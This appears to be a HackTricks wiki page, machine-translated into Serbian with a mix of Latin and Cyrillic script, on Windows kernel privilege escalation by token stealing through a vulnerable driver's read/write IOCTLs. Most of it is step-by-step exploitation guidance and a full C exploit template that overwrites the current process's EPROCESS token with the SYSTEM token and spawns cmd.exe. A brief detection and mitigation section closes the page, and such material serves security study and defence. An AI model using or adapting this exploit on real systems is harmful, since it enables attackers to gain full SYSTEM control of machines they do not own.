# <span class="translation-source-anchor" id="windows-kernel-eop-token-stealing-with-arbitrary-kernel-rw"></span>EoP u Windows kernelu: krađa tokena uz proizvoljno čitanje/pisanje u kernelu

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Pregled

Ako ranjivi upravljački program izlaže IOCTL koji napadaču omogućava proizvoljno čitanje i/ili pisanje u kernelu, podizanje privilegija na NT AUTHORITY\SYSTEM često se može postići krađom pristupnog tokena SYSTEM naloga. Ova tehnika kopira pokazivač Token iz EPROCESS strukture SYSTEM procesa u EPROCESS strukturu trenutnog procesa.<sup>[[2]](#references)</sup>

Zašto funkcioniše:
- Svaki proces ima strukturu EPROCESS koja sadrži (između ostalih polja) Token (zapravo EX_FAST_REF ka objektu tokena).
- SYSTEM proces (PID 4) ima token sa omogućenim svim privilegijama.
- Zamenom EPROCESS.Token vrednosti trenutnog procesa pokazivačem na SYSTEM token, trenutni proces odmah počinje da radi kao SYSTEM.<sup>[[1]](#references)</sup>

> Pomaci u EPROCESS strukturi razlikuju se među verzijama Windowsa. Odredite ih dinamički (pomoću simbola) ili koristite konstante specifične za verziju. Imajte na umu i da je EPROCESS.Token tipa EX_FAST_REF (najniža 3 bita su zastavice brojača referenci).

## <span class="translation-source-anchor" id="high-level-steps"></span>Koraci na visokom nivou

1) Pronađite baznu adresu ntoskrnl.exe i razrešite adresu simbola PsInitialSystemProcess.
   - Iz korisničkog režima koristite NtQuerySystemInformation(SystemModuleInformation) ili EnumDeviceDrivers da biste dobili bazne adrese učitanih upravljačkih programa.
   - Dodajte pomak PsInitialSystemProcess (dobijen iz simbola ili reverznim inženjeringom) baznoj adresi kernela da biste dobili njegovu adresu.
2) Pročitajte pokazivač na PsInitialSystemProcess → to je pokazivač u kernelu na EPROCESS strukturu procesa SYSTEM.
3) Iz EPROCESS strukture procesa SYSTEM pročitajte pomake UniqueProcessId i ActiveProcessLinks da biste pratili dvostruko povezanu listu EPROCESS struktura (ActiveProcessLinks.Flink/Blink) dok ne pronađete EPROCESS čiji je UniqueProcessId jednak vrednosti GetCurrentProcessId(). Sačuvajte oba:
   - EPROCESS_SYSTEM (za SYSTEM)
   - EPROCESS_SELF (za trenutni proces)
4) Pročitajte vrednost SYSTEM tokena: Token_SYS = *(EPROCESS_SYSTEM + TokenOffset).
   - Maskirajte najniža 3 bita: Token_SYS_masked = Token_SYS & ~0xF (obično ~0xF ili ~0x7, u zavisnosti od verzije; na x64 se koriste najniža 3 bita — maska 0xFFFFFFFFFFFFFFF8).
5) Opcija A (uobičajena): Sačuvajte najniža 3 bita svog trenutnog tokena i spojite ih sa pokazivačem SYSTEM tokena da bi ugrađeni brojač referenci ostao dosledan.
   - Мој_токен = *(EPROCESS_SELF + TokenOffset)
   - Token_NEW = (Token_SYS_masked | (Token_ME & 0x7))
6) Upišite Token_NEW nazad u (EPROCESS_SELF + TokenOffset) koristeći primitivu za pisanje u kernelu.
7) Vaš trenutni proces sada radi kao SYSTEM. Po želji pokrenite novi cmd.exe ili powershell.exe da biste to potvrdili.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="pseudocode"></span>Псеудокод

Испод је основни пример који користи само два IOCTL-а рањивог управљачког програма: један за читање 8 бајтова из језгра, а други за писање 8 бајтова у језгро. Замените их интерфејсом свог управљачког програма.<sup>[[1]](#references)</sup>

```c
#include <Windows.h>
#include <Psapi.h>
#include <stdint.h>

// Device + IOCTLs are driver-specific
#define DEV_PATH   "\\\\.\\VulnDrv"
#define IOCTL_KREAD  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KWRITE CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Version-specific (examples only – resolve per build!)
static const uint32_t Off_EPROCESS_UniquePid    = 0x448; // varies
static const uint32_t Off_EPROCESS_Token        = 0x4b8; // varies
static const uint32_t Off_EPROCESS_ActiveLinks  = 0x448 + 0x8; // often UniquePid+8, varies

BOOL kread_qword(HANDLE h, uint64_t kaddr, uint64_t *out) {
    struct { uint64_t addr; } in; struct { uint64_t val; } outb; DWORD ret;
    in.addr = kaddr; return DeviceIoControl(h, IOCTL_KREAD, &in, sizeof(in), &outb, sizeof(outb), &ret, NULL) && (*out = outb.val, TRUE);
}
BOOL kwrite_qword(HANDLE h, uint64_t kaddr, uint64_t val) {
    struct { uint64_t addr, val; } in; DWORD ret;
    in.addr = kaddr; in.val = val; return DeviceIoControl(h, IOCTL_KWRITE, &in, sizeof(in), NULL, 0, &ret, NULL);
}

// Get ntoskrnl base (one option)
uint64_t get_nt_base(void) {
    LPVOID drivers[1024]; DWORD cbNeeded;
    if (EnumDeviceDrivers(drivers, sizeof(drivers), &cbNeeded) && cbNeeded >= sizeof(LPVOID)) {
        return (uint64_t)drivers[0]; // first is typically ntoskrnl
    }
    return 0;
}

int main(void) {
    HANDLE h = CreateFileA(DEV_PATH, GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return 1;

    // 1) Resolve PsInitialSystemProcess
    uint64_t nt = get_nt_base();
    uint64_t PsInitialSystemProcess = nt + /*offset of symbol*/ 0xDEADBEEF; // resolve per build

    // 2) Read SYSTEM EPROCESS
    uint64_t EPROC_SYS; kread_qword(h, PsInitialSystemProcess, &EPROC_SYS);

    // 3) Walk ActiveProcessLinks to find current EPROCESS
    DWORD myPid = GetCurrentProcessId();
    uint64_t cur = EPROC_SYS; // list is circular
    uint64_t EPROC_ME = 0;
    do {
        uint64_t pid; kread_qword(h, cur + Off_EPROCESS_UniquePid, &pid);
        if ((DWORD)pid == myPid) { EPROC_ME = cur; break; }
        uint64_t flink; kread_qword(h, cur + Off_EPROCESS_ActiveLinks, &flink);
        cur = flink - Off_EPROCESS_ActiveLinks; // CONTAINING_RECORD
    } while (cur != EPROC_SYS);

    // 4) Read tokens
    uint64_t tok_sys, tok_me;
    kread_qword(h, EPROC_SYS + Off_EPROCESS_Token, &tok_sys);
    kread_qword(h, EPROC_ME  + Off_EPROCESS_Token, &tok_me);

    // 5) Mask EX_FAST_REF low bits and splice refcount bits
    uint64_t tok_sys_mask = tok_sys & ~0xF; // or ~0x7 on some builds
    uint64_t tok_new = tok_sys_mask | (tok_me & 0x7);

    // 6) Write back
    kwrite_qword(h, EPROC_ME + Off_EPROCESS_Token, tok_new);

    // 7) We are SYSTEM now
    system("cmd.exe");
    return 0;
}
```

Notes:
- Офсети: Користите WinDbg-ов `dt nt!_EPROCESS` са PDB-овима циљног система или учитавач симбола у време извршавања да бисте добили исправне офсете. Не уносите их насумично као фиксне вредности.
- Маска: На x64, токен је EX_FAST_REF; најнижа 3 бита су битови бројача референци. Ако задржите изворне најниже битове токена, избећи ћете непосредне недоследности бројача референци.
- Стабилност: Предност дајте подизању привилегија тренутног процеса; ако подигнете привилегије краткотрајног помоћног процеса, по његовом гашењу можете изгубити SYSTEM.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="detection--mitigation"></span>Откривање и ублажавање ризика
- Основни узрок је учитавање непотписаних или непоузданих управљачких програма трећих страна који излажу моћне IOCTL-ове.
- Листа блокираних управљачких програма језгра (HVCI/CI), DeviceGuard и правила за смањење површине напада могу спречити учитавање рањивих управљачких програма.
- EDR може да надгледа сумњиве низове IOCTL позива који омогућавају произвољно читање/писање, као и замену токена.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [HTB Reaper: цурење путем форматираног низа + преписивање стека прекорачењем бафера → ROP са VirtualAlloc (RCE) и крађа токена језгра](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [2] [FuzzySecurity – Windows Kernel ExploitDev (примери крађе токена)](https://www.fuzzysecurity.com/tutorials/expDev/17.html)

{{#include ../../banners/hacktricks-training.md}}
